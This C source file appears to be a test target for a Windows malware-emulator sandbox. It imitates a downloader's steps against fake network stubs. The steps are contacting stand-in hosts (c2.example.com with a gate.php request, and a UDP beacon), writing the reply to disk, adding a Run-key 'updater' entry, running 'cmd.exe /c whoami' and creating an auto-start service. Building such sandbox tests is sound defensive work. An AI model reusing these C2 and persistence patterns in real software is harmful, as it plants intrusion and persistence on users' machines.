// Emulator sandbox target (tests/fixtures/emu_sandbox.cmake, tests/test_emu_sandbox.cpp): what a typical downloader
// does, against the sandbox's fake network and stubs. Resolves a host (getaddrinfo), connects, sends a request and
// receives the canned reply, writes it to a file, reads and writes registry keys, starts a thread that resolves a
// second host (gethostbyname) and sends a UDP datagram, shows a message box, tries COM, a window and a child process.
// Prints one line per step and exits with 17 when every step saw what the sandbox promises.
#define _WINSOCK_DEPRECATED_NO_WARNINGS
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <objbase.h>
#include <stdio.h>
#include <string.h>

static DWORD WINAPI beacon(void* arg) {
    (void)arg;
    SOCKET s = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    struct hostent* h = gethostbyname("beacon.example.net");
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_port = htons(53);
    if (h && h->h_addr_list[0]) memcpy(&a.sin_addr, h->h_addr_list[0], 4);
    const int n = sendto(s, "ping", 4, 0, (struct sockaddr*)&a, sizeof(a));
    closesocket(s);
    Sleep(20);
    return n == 4 && h ? 21 : 1;
}

int main(void) {
    int ok = 1;
    WSADATA wsa;
    const int ws = WSAStartup(MAKEWORD(2, 2), &wsa);
    printf("wsastartup %d version %d.%d\n", ws, LOBYTE(wsa.wVersion), HIBYTE(wsa.wVersion));
    ok &= ws == 0;

    struct addrinfo hints, *ai = NULL;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    const int gai = getaddrinfo("c2.example.com", "80", &hints, &ai);
    char ip[32] = "?";
    if (!gai && ai) inet_ntop(AF_INET, &((struct sockaddr_in*)ai->ai_addr)->sin_addr, ip, sizeof(ip));
    printf("resolve %d c2.example.com %s\n", gai, ip);
    ok &= gai == 0 && ai != NULL;

    SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    const int c = ai ? connect(s, ai->ai_addr, (int)ai->ai_addrlen) : -1;
    if (ai) freeaddrinfo(ai);
    static const char req[] = "GET /gate.php?id=42 HTTP/1.1\r\nHost: c2.example.com\r\n\r\n";
    const int sent = send(s, req, (int)sizeof(req) - 1, 0);
    char reply[256];
    const int got = recv(s, reply, (int)sizeof(reply) - 1, 0);
    reply[got > 0 ? got : 0] = 0;
    closesocket(s);
    char first[64];
    sscanf_s(reply, "%63[^\r\n]", first, (unsigned)sizeof(first));
    printf("connect %d sent %d received %d: %s\n", c, sent, got, got > 0 ? first : "");
    ok &= c == 0 && sent == (int)sizeof(req) - 1 && got > 0;

    HANDLE f = CreateFileW(L"C:\\Users\\User\\AppData\\Local\\Temp\\emu_net.dat", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, NULL);
    DWORD written = 0;
    if (f != INVALID_HANDLE_VALUE) {
        WriteFile(f, reply, got > 0 ? (DWORD)got : 0, &written, NULL);
        CloseHandle(f);
    }
    printf("file %lu bytes\n", written);
    ok &= written == (DWORD)got;

    HKEY k;
    wchar_t product[64] = L"";
    DWORD type = 0, size = sizeof(product);
    LSTATUS rs = RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", 0, KEY_READ, &k);
    if (!rs) {
        rs = RegQueryValueExW(k, L"ProductName", NULL, &type, (BYTE*)product, &size);
        RegCloseKey(k);
    }
    static const wchar_t run[] = L"C:\\Users\\User\\AppData\\Local\\Temp\\emu_net.exe";
    LSTATUS ws_ = RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, NULL, 0,
                                  KEY_WRITE, NULL, &k, NULL);
    if (!ws_) {
        ws_ = RegSetValueExW(k, L"updater", 0, REG_SZ, (const BYTE*)run, sizeof(run));
        RegCloseKey(k);
    }
    printf("registry read %ld %ls write %ld\n", rs, product, ws_);
    ok &= !rs && !ws_;

    HANDLE th = CreateThread(NULL, 0, beacon, NULL, 0, NULL);
    WaitForSingleObject(th, 5000);
    DWORD code = 0;
    GetExitCodeThread(th, &code);
    CloseHandle(th);
    printf("thread %lu\n", code);
    ok &= code == 21;

    const int mb = MessageBoxW(NULL, L"Installing update", L"Updater", MB_OKCANCEL);
    const HRESULT ci = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    void* unk = NULL;
    static const GUID clsid_shell_link = { 0x00021401, 0, 0, { 0xC0, 0, 0, 0, 0, 0, 0, 0x46 } };
    static const GUID iid_unknown = { 0, 0, 0, { 0xC0, 0, 0, 0, 0, 0, 0, 0x46 } };
    const HRESULT cc = CoCreateInstance(&clsid_shell_link, NULL, CLSCTX_INPROC_SERVER, &iid_unknown, &unk);
    CoUninitialize();
    printf("messagebox %d coinit 0x%lX cocreate 0x%lX\n", mb, (unsigned long)ci, (unsigned long)cc);
    ok &= mb == IDOK && ci == S_OK && FAILED(cc) && !unk;

    WNDCLASSW wc;
    memset(&wc, 0, sizeof(wc));
    wc.lpfnWndProc = DefWindowProcW;
    wc.lpszClassName = L"EmuNetWindow";
    const ATOM atom = RegisterClassW(&wc);
    HWND w = CreateWindowExW(0, L"EmuNetWindow", L"hidden", WS_OVERLAPPEDWINDOW, 0, 0, 100, 100, NULL, NULL, NULL, NULL);
    printf("window %s (class %s)\n", w ? "created" : "failed", atom ? "registered" : "failed");
    ok &= !w;

    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    wchar_t cmd[] = L"cmd.exe /c whoami > C:\\Users\\Public\\who.txt";
    const BOOL cp = CreateProcessW(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    printf("process %s\n", cp ? "started" : "refused");
    ok &= !cp;

    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    SC_HANDLE svc = scm ? CreateServiceW(scm, L"EmuNetSvc", L"Emu Net Updater", SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
                                         SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, run, NULL, NULL, NULL, NULL, NULL)
                        : NULL;
    const BOOL started = svc && StartServiceW(svc, 0, NULL);
    if (svc) CloseServiceHandle(svc);
    if (scm) CloseServiceHandle(scm);
    printf("service %s %s\n", svc ? "created" : "failed", started ? "started" : "not started");
    ok &= svc && started;

    WSACleanup();
    return ok ? 17 : 1;
}
